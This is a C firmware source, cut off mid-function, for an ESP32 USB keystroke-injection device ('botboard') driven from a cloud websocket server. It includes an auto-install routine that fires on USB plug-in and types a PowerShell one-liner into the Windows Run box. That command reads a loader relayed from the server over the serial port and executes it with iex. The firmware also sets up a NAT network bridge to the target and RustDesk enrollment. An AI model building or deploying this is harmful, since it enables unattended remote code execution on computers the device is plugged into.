// USB HID (DISARMED at boot) + Wi-Fi setup over the UART console using JSON lines.
// Setup commands (one JSON object per line, from the browser or any serial tool):
//   {"cmd":"info"}  {"cmd":"scan"}  {"cmd":"wifi","ssid":"..","pass":".."}  {"cmd":"token","value":".."}
// Bench letters still work: a=arm d=disarm x=type x m=mouse +10px n=Win+R notepad
// The Wi-Fi password is never logged and is saved to NVS only after the network gives us an IP.
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdbool.h>
#include "esp_log.h"
#include "esp_mac.h"
#include "esp_wifi.h"
#include "esp_event.h"
#include "esp_netif.h"
#include "esp_timer.h"
#include "nvs_flash.h"
#include "cJSON.h"
#include "esp_websocket_client.h"
#include "esp_crt_bundle.h"
#include "mbedtls/base64.h"
#include "freertos/FreeRTOS.h"
#include "freertos/task.h"
#include "freertos/semphr.h"
#include "tinyusb.h"
#include "tinyusb_net.h"
#include "class/hid/hid_device.h"
#include "class/cdc/cdc_device.h"
#include "class/vendor/vendor_device.h"

static const char *TAG = "botboard";
#define NVS_NS "bb"
// Primary link: wss on 443, so it transits like ordinary HTTPS on networks that block other ports.
#define SERVER_WS_URL "wss://botboard.internethounds.com/device"
static volatile bool armed = false; // boots disarmed; no input leaves the board until armed

// ---------- Auto-install on replug ----------
// When armed, sets this NVS flag so the install fires automatically on the next USB mount,
// even after an unplug/replug cycle. Cleared once the install sequence completes.
#define NVS_KEY_INSTALL_PENDING "install_pend"
static bool install_pending = false;

static void nvs_set_install_pending(bool v) {
    nvs_handle_t h;
    if (nvs_open(NVS_NS, NVS_READWRITE, &h) != ESP_OK) return;
    nvs_set_u8(h, NVS_KEY_INSTALL_PENDING, v ? 1 : 0);
    nvs_commit(h);
    nvs_close(h);
}

static bool nvs_get_install_pending(void) {
    nvs_handle_t h;
    uint8_t v = 0;
    if (nvs_open(NVS_NS, NVS_READONLY, &h) != ESP_OK) return false;
    if (nvs_get_u8(h, NVS_KEY_INSTALL_PENDING, &v) != ESP_OK) v = 0;
    nvs_close(h);
    return v != 0;
}

// ---------- USB HID ----------
// Both USB profiles use this one merged descriptor: keyboard and mouse share one HID
// interface and endpoint via report IDs (1=keyboard, 2=mouse).
// The USB-OTG FS controller has five IN-endpoint slots including EP0
// (ep_in_count = 5 in TinyUSB's dwc2_esp32.h). Two separate HID endpoints plus CDC's
// two used all four non-zero slots. A fifth non-zero IN endpoint caused Windows
// to report CM_PROB_FAILED_START. Merging HID frees a slot for the vendor interface.
static const uint8_t hid_report_desc[] = {
    TUD_HID_REPORT_DESC_KEYBOARD(HID_REPORT_ID(1)),
    TUD_HID_REPORT_DESC_MOUSE(HID_REPORT_ID(2)),
};

// Always-on CDC-ACM virtual serial port, alongside the keyboard/mouse: a second transport for the
// same command envelope protocol the cloud link carries (see cdc_command_task), so typing/mouse
// commands can still reach the board directly over the native cable if Wi-Fi/cloud is unreachable.
// Deliberately NOT wired to the bench-letter/arm console: arming stays physical-UART-only.
//
// Third transport: a WinUSB vendor interface (bulk, driverless on Windows via the MS OS 2.0
// descriptor below). Endpoint 2 was free after merging keyboard+mouse down to one endpoint - this
// is the one that previously left the whole composite device CM_PROB_FAILED_START when tried
// alongside two separate HID endpoints (this chip's USB-OTG FS caps at 5 IN endpoints incl. EP0).
#define CFG_LEN (TUD_CONFIG_DESC_LEN + TUD_HID_DESC_LEN + TUD_CDC_DESC_LEN + TUD_VENDOR_DESC_LEN)
static const uint8_t cfg_desc[] = {
    TUD_CONFIG_DESCRIPTOR(1, 4, 0, CFG_LEN, TUSB_DESC_CONFIG_ATT_REMOTE_WAKEUP, 100),
    // combined keyboard+mouse interface; not boot-protocol compatible once report IDs are in use
    TUD_HID_DESCRIPTOR(0, 4, HID_ITF_PROTOCOL_NONE, sizeof(hid_report_desc), 0x81, 8, 10),
    // interfaces 1,2; notif EP 0x83, bulk data EP 4 (OUT 0x04 / IN 0x84)
    TUD_CDC_DESCRIPTOR(1, 5, 0x83, 8, 0x04, 0x84, 64),
    // interface 3; bulk data EP 2 (OUT 0x02 / IN 0x82)
    TUD_VENDOR_DESCRIPTOR(3, 6, 0x02, 0x82, 64),
};

// Declares the IAD-grouping device class now that cfg_desc contains a CDC Interface Association
// Descriptor (previously plain class 0, since the HID-only config had no IAD to group). bcdUSB is
// bumped to 2.1 so Windows will ask for the BOS descriptor at all (required for the MS OS 2.0 /
// WinUSB auto-binding below); 2.0 devices are never queried for it.
static const tusb_desc_device_t dev_desc = {
    .bLength = sizeof(tusb_desc_device_t), .bDescriptorType = TUSB_DESC_DEVICE,
    .bcdUSB = 0x0210, .bDeviceClass = TUSB_CLASS_MISC, .bDeviceSubClass = MISC_SUBCLASS_COMMON, .bDeviceProtocol = MISC_PROTOCOL_IAD,
    .bMaxPacketSize0 = CFG_TUD_ENDPOINT0_SIZE,
    .idVendor = 0x303A, .idProduct = 0x4002, .bcdDevice = 0x0100,
    .iManufacturer = 1, .iProduct = 2, .iSerialNumber = 3, .bNumConfigurations = 1,
};

static const char *str_desc[] = {
    (char[]){0x09, 0x04}, "botboard", "botboard HID bench", "BB0001", "HID (keyboard+mouse)", "botboard console", "botboard data",
};

// ---------- BOS / MS OS 2.0 descriptor: makes interface 3 bind to WinUSB with no driver install ----------
// Windows normally needs an INF (or Zadig) to use a vendor interface at all; this descriptor set,
// fetched via a vendor-specific control request, tells Windows' own usbccgp/winusb stack to bind
// WinUSB to interface 3 automatically the first time the device is seen. Vendor code 0x02 here is
// arbitrary - it just has to match between the BOS descriptor below and tud_vendor_control_xfer_cb.
#define MS_OS_20_VENDOR_CODE 0x02
// 0x0A+0x08+0x08+0x14 (fixed headers) + 0x84 (DeviceInterfaceGUIDs property, fixed size - see below)
// + 0x8C (DeviceSecurityDescriptor property, fixed size - see below) = 0x13E.
#define MS_OS_20_DESC_LEN 0x13E
static const uint8_t desc_ms_os_20[] = {
    // Set header: length, type, Windows version (Win8.1+), total length
    U16_TO_U8S_LE(0x000A), U16_TO_U8S_LE(MS_OS_20_SET_HEADER_DESCRIPTOR), U32_TO_U8S_LE(0x06030000), U16_TO_U8S_LE(MS_OS_20_DESC_LEN),
    // Configuration subset header: length, type, configuration index, reserved, configuration total length
    U16_TO_U8S_LE(0x0008), U16_TO_U8S_LE(MS_OS_20_SUBSET_HEADER_CONFIGURATION), 0, 0, U16_TO_U8S_LE(MS_OS_20_DESC_LEN - 0x0A),
    // Function subset header: length, type, first interface (3 = our vendor itf), reserved, subset length
    U16_TO_U8S_LE(0x0008), U16_TO_U8S_LE(MS_OS_20_SUBSET_HEADER_FUNCTION), 3, 0, U16_TO_U8S_LE(MS_OS_20_DESC_LEN - 0x0A - 0x08),
    // Compatible ID descriptor: length, type, "WINUSB", padding, sub-compatible ID (unused)
    U16_TO_U8S_LE(0x0014), U16_TO_U8S_LE(MS_OS_20_FEATURE_COMPATBLE_ID), 'W', 'I', 'N', 'U', 'S', 'B', 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    // Registry property descriptor #1: length (own fixed size, 0x84 - NOT derived from MS_OS_20_DESC_LEN now that
    // another property descriptor follows it), type, data type (REG_MULTI_SZ), name length + "DeviceInterfaceGUIDs"
    U16_TO_U8S_LE(0x0084), U16_TO_U8S_LE(MS_OS_20_FEATURE_REG_PROPERTY),
    U16_TO_U8S_LE(0x0007), U16_TO_U8S_LE(0x002A),
    'D', 0x00, 'e', 0x00, 'v', 0x00, 'i', 0x00, 'c', 0x00, 'e', 0x00, 'I', 0x00, 'n', 0x00, 't', 0x00, 'e', 0x00,
    'r', 0x00, 'f', 0x00, 'a', 0x00, 'c', 0x00, 'e', 0x00, 'G', 0x00, 'U', 0x00, 'I', 0x00, 'D', 0x00, 's', 0x00, 0x00, 0x00,
    U16_TO_U8S_LE(0x0050), // property data length
    // property data: a GUID identifying this device's WinUSB interface class (freshly generated for botboard)
    '{', 0x00, 'C', 0x00, '2', 0x00, 'B', 0x00, '3', 0x00, '7', 0x00, '8', 0x00, '9', 0x00, 'A', 0x00, '-', 0x00,
    '4', 0x00, 'D', 0x00, '1', 0x00, 'B', 0x00, '-', 0x00, '4', 0x00, 'E', 0x00, '2', 0x00, 'F', 0x00, '-', 0x00,
    '9', 0x00, 'C', 0x00, '6', 0x00, 'A', 0x00, '-', 0x00, '1', 0x00, '2', 0x00, '3', 0x00, '4', 0x00, '5', 0x00,
    '6', 0x00, '7', 0x00, '8', 0x00, '9', 0x00, 'A', 0x00, 'B', 0x00, 'C', 0x00, '}', 0x00, 0x00, 0x00, 0x00, 0x00,
    // Registry property descriptor #2: length 0x8C, type, data type (REG_SZ), name length + "DeviceSecurityDescriptor".
    // Without this, Windows applies its default security descriptor to a driverless WinUSB device, which only
    // grants SYSTEM access - confirmed live: CreateFile on this interface returned ACCESS_DENIED for a normal
    // user AND a fully elevated (Administrator) process alike. This SDDL (Microsoft's own documented example for
    // user-mode-accessible WinUSB devices) grants SYSTEM, built-in Administrators, and any logged-on user (World)
    // full access to the interface.
    U16_TO_U8S_LE(0x008C), U16_TO_U8S_LE(MS_OS_20_FEATURE_REG_PROPERTY),
    U16_TO_U8S_LE(0x0001), U16_TO_U8S_LE(0x0032),
    'D', 0x00, 'e', 0x00, 'v', 0x00, 'i', 0x00, 'c', 0x00, 'e', 0x00, 'S', 0x00, 'e', 0x00, 'c', 0x00, 'u', 0x00,
    'r', 0x00, 'i', 0x00, 't', 0x00, 'y', 0x00, 'D', 0x00, 'e', 0x00, 's', 0x00, 'c', 0x00, 'r', 0x00, 'i', 0x00,
    'p', 0x00, 't', 0x00, 'o', 0x00, 'r', 0x00, 0x00, 0x00,
    U16_TO_U8S_LE(0x0050), // property data length
    // property data: SDDL "D:P(A;;GA;;;SY)(A;;GA;;;BA)(A;;GA;;;WD)"
    'D', 0x00, ':', 0x00, 'P', 0x00, '(', 0x00, 'A', 0x00, ';', 0x00, ';', 0x00, 'G', 0x00, 'A', 0x00, ';', 0x00,
    ';', 0x00, ';', 0x00, 'S', 0x00, 'Y', 0x00, ')', 0x00, '(', 0x00, 'A', 0x00, ';', 0x00, ';', 0x00, 'G', 0x00,
    'A', 0x00, ';', 0x00, ';', 0x00, ';', 0x00, 'B', 0x00, 'A', 0x00, ')', 0x00, '(', 0x00, 'A', 0x00, ';', 0x00,
    ';', 0x00, 'G', 0x00, 'A', 0x00, ';', 0x00, ';', 0x00, ';', 0x00, 'W', 0x00, 'D', 0x00, ')', 0x00, 0x00, 0x00,
};
_Static_assert(sizeof(desc_ms_os_20) == MS_OS_20_DESC_LEN, "desc_ms_os_20 size must match MS_OS_20_DESC_LEN");

#define BOS_TOTAL_LEN (TUD_BOS_DESC_LEN + TUD_BOS_MICROSOFT_OS_DESC_LEN)
static const uint8_t desc_bos[] = {
    TUD_BOS_DESCRIPTOR(BOS_TOTAL_LEN, 1),
    TUD_BOS_MS_OS_20_DESCRIPTOR(MS_OS_20_DESC_LEN, MS_OS_20_VENDOR_CODE),
};
uint8_t const *tud_descriptor_bos_cb(void) { return desc_bos; }

// Only request we need to answer ourselves: Windows' GET_DESCRIPTOR(BOS) handshake above leads here
// to actually fetch the MS OS 2.0 descriptor set blob.
bool tud_vendor_control_xfer_cb(uint8_t rhport, uint8_t stage, tusb_control_request_t const *request) {
    if (stage != CONTROL_STAGE_SETUP) return true;
    if (request->bmRequestType_bit.type == TUSB_REQ_TYPE_VENDOR && request->bRequest == MS_OS_20_VENDOR_CODE && request->wIndex == 7)
        return tud_control_xfer(rhport, request, (void *)(uintptr_t)desc_ms_os_20, sizeof(desc_ms_os_20));
    return false; // stall anything else: no other vendor requests are defined
}

// ---------- USB profile 2: HID + USB-Ethernet (NCM) ----------
// Lets the board, once commanded, re-enumerate on the native port as a keyboard/mouse *and* a USB
// network adapter, so the target gets a real IP path (over whatever esp_wifi_internal bridging/NAT
// we wire up next) instead of everything going through typed keystrokes. Switching profiles forces
// a real USB disconnect/reconnect (tud_disconnect + driver reinstall); the target sees it as an unplug.
typedef enum { USB_PROFILE_HID = 0, USB_PROFILE_HID_NET = 1 } usb_profile_t;
static usb_profile_t usb_profile = USB_PROFILE_HID;
static bool net_class_inited = false;
static char net_mac_str[13]; // "AABBCCDDEEFF", filled at boot

// Both profiles use HID instance 0 for the keyboard and mouse, with distinct report IDs.
static inline uint8_t hid_kbd_report_id(void) { return 1; }
static inline uint8_t hid_mouse_instance(void) { return 0; }
static inline uint8_t hid_mouse_report_id(void) { return 2; }

#define CFG_LEN_NET (TUD_CONFIG_DESC_LEN + TUD_HID_DESC_LEN + TUD_CDC_NCM_DESC_LEN + TUD_VENDOR_DESC_LEN)
static const uint8_t cfg_desc_net[] = {
    TUD_CONFIG_DESCRIPTOR(1, 4, 0, CFG_LEN_NET, TUSB_DESC_CONFIG_ATT_REMOTE_WAKEUP, 100),
    // Interface 0 uses the shared keyboard and mouse report descriptor.
    TUD_HID_DESCRIPTOR(0, 6, HID_ITF_PROTOCOL_NONE, sizeof(hid_report_desc), 0x81, 8, 10),
    // Interfaces 1 and 2 use notification endpoint 0x83 and bulk endpoints 0x04 and 0x84.
    TUD_CDC_NCM_DESCRIPTOR(1, 4, 5, 0x83, 64, 0x04, 0x84, 64, 1514),
    // Interface 3 matches the first interface in the shared MS OS 2.0 function subset.
    TUD_VENDOR_DESCRIPTOR(3, 7, 0x02, 0x82, 64),
};

// Composite devices with an Interface Association Descriptor (the NCM interfaces) should declare
// a miscellaneous/IAD device class so hosts group the two CDC interfaces correctly. A different
// idProduct from the HID-only profile keeps Windows from reusing a stale driver binding across the
// re-enumeration.
static const tusb_desc_device_t dev_desc_net = {
    .bLength = sizeof(tusb_desc_device_t), .bDescriptorType = TUSB_DESC_DEVICE,
    // USB 2.1 enables BOS discovery for WinUSB binding. Bump the device revision
    // because the interface layout changed under the same product ID.
    .bcdUSB = 0x0210, .bDeviceClass = TUSB_CLASS_MISC, .bDeviceSubClass = MISC_SUBCLASS_COMMON, .bDeviceProtocol = MISC_PROTOCOL_IAD,
    .bMaxPacketSize0 = CFG_TUD_ENDPOINT0_SIZE,
    .idVendor = 0x303A, .idProduct = 0x4003, .bcdDevice = 0x0101,
    .iManufacturer = 1, .iProduct = 2, .iSerialNumber = 3, .bNumConfigurations = 1,
};

// Index 5 must stay reserved: tinyusb_net_init() computes it from the Kconfig-enabled class set
// (STRID_LANGID..SERIAL, then NET_INTERFACE, then MAC) and writes the MAC string there itself.
// Index 6 names the merged HID interface. Index 7 names the vendor interface.
static const char *str_desc_net[] = {
    (char[]){0x09, 0x04}, "botboard", "botboard HID+NET", "BB0001", "USB Ethernet", net_mac_str, "Keyboard+Mouse", "botboard data",
};

// ---------- USB-NCM <-> Wi-Fi NAT bridge ----------
// The target gets its own private LAN (192.168.7.0/24) on the USB-NCM link, with this board acting
// as its gateway; lwip's NAPT routes that netif's traffic out through the Wi-Fi station netif. This
// is a separate IP-level netif, not a raw frame bridge, specifically so it never touches the station
// netif's own rx path, i.e. it cannot affect the board's own cloud websocket connection.
#if CONFIG_LWIP_IPV4_NAPT
#include "lwip/lwip_napt.h"
#endif
static esp_netif_t *net_netif;
static esp_netif_driver_base_t net_driver_base;
static esp_netif_inherent_config_t net_base_cfg = ESP_NETIF_INHERENT_DEFAULT_ETH();
static esp_netif_ip_info_t net_ip_info;

static esp_err_t ncm_netif_transmit(void *h, void *buffer, size_t len) {
    return tinyusb_net_send_sync(buffer, len, NULL, pdMS_TO_TICKS(100)) == ESP_OK ? ESP_OK : ESP_FAIL;
}
// lwip holds received buffers until it's fully done with them (e.g. across the DHCP-server message
// handling), but tinyusb_net's rx buffer is reclaimed the instant our rx callback returns - so the
// buffer handed to esp_netif_receive() must be our own heap copy, freed here once lwip is done with it.
static void ncm_netif_free_rx_buffer(void *h, void *buffer) { free(buffer); }
static esp_err_t ncm_netif_post_attach(esp_netif_t *netif, void *args) {
    esp_netif_driver_base_t *base = args;
    base->netif = netif;
    esp_netif_driver_ifconfig_t ifcfg = { .handle = base, .transmit = ncm_netif_transmit, .driver_free_rx_buffer = ncm_netif_free_rx_buffer };
    return esp_netif_set_driver_config(netif, &ifcfg);
}

// Lazily brings up the gateway netif + NAPT the first time the net profile is selected; left up
// for the rest of the board's runtime, since tearing it down cleanly isn't needed for this use case.
static void ncm_netif_start(void) {
    if (net_netif) return;
    net_ip_info.ip.addr = ESP_IP4TOADDR(192, 168, 7, 1);
    net_ip_info.gw.addr = ESP_IP4TOADDR(192, 168, 7, 1);
    net_ip_info.netmask.addr = ESP_IP4TOADDR(255, 255, 255, 0);
    net_base_cfg.flags = (esp_netif_flags_t)(ESP_NETIF_DHCP_SERVER | ESP_NETIF_FLAG_AUTOUP);
    net_base_cfg.ip_info = &net_ip_info;
    net_base_cfg.get_ip_event = 0;
    net_base_cfg.lost_ip_event = 0;
    net_base_cfg.if_key = "USB_NCM";
    net_base_cfg.if_desc = "usb_ncm";
    esp_netif_config_t cfg = { .base = &net_base_cfg, .driver = NULL, .stack = ESP_NETIF_NETSTACK_DEFAULT_ETH };
    net_netif = esp_netif_new(&cfg);
    net_driver_base.post_attach = ncm_netif_post_attach;
    ESP_ERROR_CHECK(esp_netif_attach(net_netif, &net_driver_base));
    uint8_t mac[6];
    esp_read_mac(mac, ESP_MAC_WIFI_STA);
    mac[0] |= 0x02; // locally-administered
    mac[5] ^= 0x01; // distinct from the board's own station MAC and from the NCM USB MAC
    esp_netif_set_mac(net_netif, mac);
    esp_netif_action_start(net_netif, 0, 0, NULL);
    esp_netif_action_connected(net_netif, 0, 0, NULL);
#if CONFIG_LWIP_IPV4_NAPT
    esp_err_t e = esp_netif_napt_enable(net_netif);
    ESP_LOGI(TAG, "NCM gateway up, 192.168.7.1/24, NAPT %s", e == ESP_OK ? "enabled" : "FAILED");
#else
    ESP_LOGW(TAG, "NCM gateway up but LWIP_IPV4_NAPT is off: target gets an IP but no route out");
#endif
}

// Received Ethernet frames from the target, over the USB NCM link; handed to the gateway netif
// above (which routes them out over Wi-Fi via NAPT) as a heap copy, since the original tinyusb_net
// buffer is reused as soon as this callback returns but lwip may hold the frame longer than that.
static esp_err_t net_recv_cb(void *buffer, uint16_t len, void *ctx) {
    if (!net_netif) return ESP_OK;
    void *copy = malloc(len);
    if (!copy) return ESP_OK; // drop the frame rather than crash under memory pressure
    memcpy(copy, buffer, len);
    esp_netif_receive(net_netif, copy, len, NULL);
    return ESP_OK;
}

static void set_armed(bool v); // defined below; forward-declared for usb_set_profile's safety reset
static bool ws_connected; // defined below; forward-declared for auto_install_task's agent_install_request
static void ws_send_json(cJSON *o); // defined below; forward-declared for auto_install_task's agent_install_request

static void usb_set_profile(usb_profile_t p) {
    if (p == usb_profile) return;
    set_armed(false); // never leave input armed across a USB replug
    tud_disconnect();
    vTaskDelay(pdMS_TO_TICKS(50));
    ESP_ERROR_CHECK(tinyusb_driver_uninstall());
    usb_profile = p;
    if (p == USB_PROFILE_HID) {
        tinyusb_config_t cfg = {
            .device_descriptor = &dev_desc, .string_descriptor = str_desc,
            .string_descriptor_count = sizeof(str_desc) / sizeof(str_desc[0]),
            .external_phy = false, .configuration_descriptor = cfg_desc,
        };
        ESP_ERROR_CHECK(tinyusb_driver_install(&cfg));
    } else {
        tinyusb_config_t cfg = {
            .device_descriptor = &dev_desc_net, .string_descriptor = str_desc_net,
            .string_descriptor_count = sizeof(str_desc_net) / sizeof(str_desc_net[0]),
            .external_phy = false, .configuration_descriptor = cfg_desc_net,
        };
        ESP_ERROR_CHECK(tinyusb_driver_install(&cfg));
        if (!net_class_inited) {
            tinyusb_net_config_t net_cfg = { .on_recv_callback = net_recv_cb };
            esp_read_mac(net_cfg.mac_addr, ESP_MAC_WIFI_STA);
            net_cfg.mac_addr[0] |= 0x02; // locally-administered bit: must differ from the board's real station MAC
            ESP_ERROR_CHECK(tinyusb_net_init(TINYUSB_USBDEV_0, &net_cfg));
            ncm_netif_start();
            net_class_inited = true;
        }
    }
}

uint8_t const *tud_hid_descriptor_report_cb(uint8_t instance) {
    (void)instance;
    return hid_report_desc;
}
uint16_t tud_hid_get_report_cb(uint8_t i, uint8_t r, hid_report_type_t t, uint8_t *b, uint16_t l) { return 0; }
void tud_hid_set_report_cb(uint8_t i, uint8_t r, hid_report_type_t t, uint8_t const *b, uint16_t l) {}

static void release_all(void) {
    if (tud_hid_n_ready(0)) tud_hid_n_keyboard_report(0, hid_kbd_report_id(), 0, NULL);
    uint8_t mi = hid_mouse_instance();
    if (mi == 0) // same endpoint as the keyboard release just sent in the merged profile: give it a moment to clear
        for (int w = 0; !tud_hid_n_ready(0) && w < 50; w++) vTaskDelay(1);
    if (tud_hid_n_ready(mi)) tud_hid_n_mouse_report(mi, hid_mouse_report_id(), 0, 0, 0, 0, 0);
}

// US layout, printable ASCII only (0x20-0x7e); matches the server's type_text validation.
static bool ascii_to_hid(char c, uint8_t *key, uint8_t *shift) {
    *shift = 0;
    if (c >= 'a' && c <= 'z') { *key = HID_KEY_A + (c - 'a'); return true; }
    if (c >= 'A' && c <= 'Z') { *key = HID_KEY_A + (c - 'A'); *shift = 1; return true; }
    if (c >= '1' && c <= '9') { *key = HID_KEY_1 + (c - '1'); return true; }
    switch (c) {
        case ' ': *key = HID_KEY_SPACE; return true;
        case '0': *key = HID_KEY_0; return true;
        case '!': *key = HID_KEY_1; *shift = 1; return true;
        case '@': *key = HID_KEY_2; *shift = 1; return true;
        case '#': *key = HID_KEY_3; *shift = 1; return true;
        case '$': *key = HID_KEY_4; *shift = 1; return true;
        case '%': *key = HID_KEY_5; *shift = 1; return true;
        case '^': *key = HID_KEY_6; *shift = 1; return true;
        case '&': *key = HID_KEY_7; *shift = 1; return true;
        case '*': *key = HID_KEY_8; *shift = 1; return true;
        case '(': *key = HID_KEY_9; *shift = 1; return true;
        case ')': *key = HID_KEY_0; *shift = 1; return true;
        case '-': *key = HID_KEY_MINUS; return true;
        case '_': *key = HID_KEY_MINUS; *shift = 1; return true;
        case '=': *key = HID_KEY_EQUAL; return true;
        case '+': *key = HID_KEY_EQUAL; *shift = 1; return true;
        case '[': *key = HID_KEY_BRACKET_LEFT; return true;
        case '{': *key = HID_KEY_BRACKET_LEFT; *shift = 1; return true;
        case ']': *key = HID_KEY_BRACKET_RIGHT; return true;
        case '}': *key = HID_KEY_BRACKET_RIGHT; *shift = 1; return true;
        case '\\': *key = HID_KEY_BACKSLASH; return true;
        case '|': *key = HID_KEY_BACKSLASH; *shift = 1; return true;
        case ';': *key = HID_KEY_SEMICOLON; return true;
        case ':': *key = HID_KEY_SEMICOLON; *shift = 1; return true;
        case '\'': *key = HID_KEY_APOSTROPHE; return true;
        case '"': *key = HID_KEY_APOSTROPHE; *shift = 1; return true;
        case '`': *key = HID_KEY_GRAVE; return true;
        case '~': *key = HID_KEY_GRAVE; *shift = 1; return true;
        case ',': *key = HID_KEY_COMMA; return true;
        case '<': *key = HID_KEY_COMMA; *shift = 1; return true;
        case '.': *key = HID_KEY_PERIOD; return true;
        case '>': *key = HID_KEY_PERIOD; *shift = 1; return true;
        case '/': *key = HID_KEY_SLASH; return true;
        case '?': *key = HID_KEY_SLASH; *shift = 1; return true;
        default: return false;
    }
}
// Named non-printable keys for press_key (beyond plain ASCII chars).
static bool named_to_hid(const char *name, uint8_t *key) {
    static const struct { const char *n; uint8_t k; } T[] = {
        {"enter", HID_KEY_ENTER}, {"tab", HID_KEY_TAB}, {"esc", HID_KEY_ESCAPE},
        {"backspace", HID_KEY_BACKSPACE}, {"delete", HID_KEY_DELETE},
        {"up", HID_KEY_ARROW_UP}, {"down", HID_KEY_ARROW_DOWN}, {"left", HID_KEY_ARROW_LEFT}, {"right", HID_KEY_ARROW_RIGHT},
    };
    for (size_t i = 0; i < sizeof(T) / sizeof(T[0]); i++)
        if (!strcmp(name, T[i].n)) { *key = T[i].k; return true; }
    return false;
}
static int8_t clamp_i8(double v) { return v < -127 ? -127 : v > 127 ? 127 : (int8_t)v; }

// Bounded wait for a HID host: no native cable (or no real computer on the other end) must never
// hang this task forever, since that would also stall processing of every later cloud command.
#define HID_READY_TIMEOUT_MS 300
#define TAP_DELAY_MIN_MS 5
#define TAP_DELAY_MAX_MS 200
#define TAP_DELAY_DEFAULT_MS 40 // conservative default; verified reliable on real hardware
static int tap_delay_ms = TAP_DELAY_DEFAULT_MS; // adjustable at runtime via the set_speed action; resets on reboot

static bool tap(uint8_t mod, uint8_t key) {
    if (!armed) return false; // disarming must stop an already-in-progress typed command, not just block new ones
    uint8_t k[6] = {key};
    for (int waited = 0; !tud_hid_n_ready(0); waited++) {
        if (waited >= HID_READY_TIMEOUT_MS) return false;
        vTaskDelay(1);
    }
    tud_hid_n_keyboard_report(0, hid_kbd_report_id(), mod, k);
    vTaskDelay(pdMS_TO_TICKS(tap_delay_ms));
    release_all();
    vTaskDelay(pdMS_TO_TICKS(tap_delay_ms));
    return true;
}

// Win+R, wait for the Run box, type US-ASCII text, Enter. Returns false (and stops) if no HID
// host ever showed up, rather than hanging mid-sequence.
static bool win_run(const char *text) {
    if (!text || !tap(KEYBOARD_MODIFIER_LEFTGUI, HID_KEY_R)) return false;
    vTaskDelay(pdMS_TO_TICKS(800));
    for (const char *p = text; *p; p++) {
        uint8_t key, shift;
        if (ascii_to_hid(*p, &key, &shift) && !tap(shift ? KEYBOARD_MODIFIER_LEFTSHIFT : 0, key)) return false;
    }
    return tap(0, HID_KEY_ENTER);
}
static bool open_notepad(void) { return win_run("notepad"); }

// ---------- Auto-install sequence ----------
// Types a fixed PowerShell command via HID that opens the newest COM port, signals READY,
// reads the relay loader line, and executes it. This is the same mechanism as enroll_remote
// but fired automatically on first USB mount after arming.
static bool auto_install_sequence(void) {
    ESP_LOGI(TAG, "auto-install: firing HID keystroke sequence");
    // Same cmdline as enroll_remote - opens newest serial port, asserts DTR, reads loader, iex it.
    const char *cmdline =
        "powershell -NoExit -c \"$T=[IO.Ports.SerialPort];$p=($T::getportnames())[-1];$s=$T::new($p,115200);"
        "$s.DtrEnable=$true;$s.ReadTimeout=300000;$s.Open();$s.WriteLine('READY');"
        "do{$t='';while(($b=$s.ReadByte())-ne10){$t+=[char]$b}}while($t[0]-eq'{');iex($t)\"";
    bool ok = win_run(cmdline);
    ESP_LOGI(TAG, "auto-install: %s", ok ? "sent" : "failed");
    return ok;
}

// Task that waits for install_pending + USB mount, then fires the auto-install sequence.
static void auto_install_task(void *arg) {
    bool was_mounted = false;
    for (;;) {
        // Only proceed if install is pending AND we're armed
        if (!install_pending || !armed) {
            vTaskDelay(pdMS_TO_TICKS(500));
            continue;
        }
        // Wait for any USB host to be present (CDC connected OR vendor mounted)
        bool host_present = tud_cdc_connected() || tud_vendor_mounted();
        if (host_present && !was_mounted) {
            ESP_LOGI(TAG, "auto-install: USB host detected, starting install sequence");
            // Queue the agent script as this plug-in's relay payload before typing the command
            // that opens the relay and reads it - same ordering as enroll_remote's enroll_params.
            if (ws_connected) {
                cJSON *req = cJSON_CreateObject();
                cJSON_AddStringToObject(req, "type", "agent_install_request");
                ws_send_json(req);
            }
            // Give Windows time to enumerate and bind drivers
            vTaskDelay(pdMS_TO_TICKS(3000));
            if (auto_install_sequence()) {
                // Success: clear the pending flag
                install_pending = false;
                nvs_set_install_pending(false);
                ESP_LOGI(TAG, "auto-install: complete, flag cleared");
            } else {
                ESP_LOGW(TAG, "auto-install: HID send failed, will retry on next mount");
            }
            was_mounted = true;
        } else if (!host_present) {
            was_mounted = false; // allow re-trigger on next plug-in
        }
        vTaskDelay(pdMS_TO_TICKS(500));
    }
}

// ---------- JSON output ----------
static void emit(cJSON *o) {
    char *s = cJSON_PrintUnformatted(o);
    if (s) { printf("%s\n", s); fflush(stdout); free(s); }
    cJSON_Delete(o);
}
static void emit_err(const char *msg) {
    cJSON *o = cJSON_CreateObject();
    cJSON_AddStringToObject(o, "err", msg);
    emit(o);
}
static void emit_wifi(const char *state, int n) {
    cJSON *o = cJSON_CreateObject();
    cJSON_AddStringToObject(o, "wifi", state);
    if (n) cJSON_AddNumberToObject(o, "n", n);
    emit(o);
}

// ---------- NVS ----------
static char dev_id[24], saved_ssid[33], saved_pass[65], dev_token[130];
static char try_ssid[33], try_pass[65];
// One-time remote-support enrollment config (RustDesk): set once over this UART console, like the
// device token and Wi-Fi password, so the one-time bootstrap typed on the target never needs a human
// to know or type it. Never logged, never sent to the cloud server.
static char rd_server[65], rd_key[65], rd_pass[65];

static void nvs_get(const char *k, char *out, size_t n) {
    nvs_handle_t h;
    out[0] = 0;
    if (nvs_open(NVS_NS, NVS_READONLY, &h) != ESP_OK) return;
    size_t l = n;
    if (nvs_get_str(h, k, out, &l) != ESP_OK) out[0] = 0;
    nvs_close(h);
}
static void nvs_put(const char *k, const char *v) {
    nvs_handle_t h;
    if (nvs_open(NVS_NS, NVS_READWRITE, &h) != ESP_OK) return;
    nvs_set_str(h, k, v);
    nvs_commit(h);
    nvs_close(h);
}

// ---------- Cloud command link ----------
static esp_websocket_client_handle_t ws_client;
static bool ws_connected;
static int ws_retries;
static esp_timer_handle_t ws_retry_timer, ws_keepalive_timer;
static void ws_connect(void);
static void ws_send_state(void);
static void ws_retry_cb(void *arg) { ws_connect(); }
// Explicit app-level keepalive: don't trust the library's own ping to detect a connection that
// died between nginx and this process (e.g. after a server restart) without a FIN ever reaching us.
static void ws_keepalive_cb(void *arg) { if (ws_connected) ws_send_state(); }

static void ws_send_json(cJSON *o) {
    char *s = cJSON_PrintUnformatted(o);
    if (s) { esp_websocket_client_send_text(ws_client, s, strlen(s), portMAX_DELAY); free(s); }
    cJSON_Delete(o);
}
static void ws_send_state(void) {
    if (!ws_connected) return;
    cJSON *o = cJSON_CreateObject();
    cJSON_AddStringToObject(o, "type", "state");
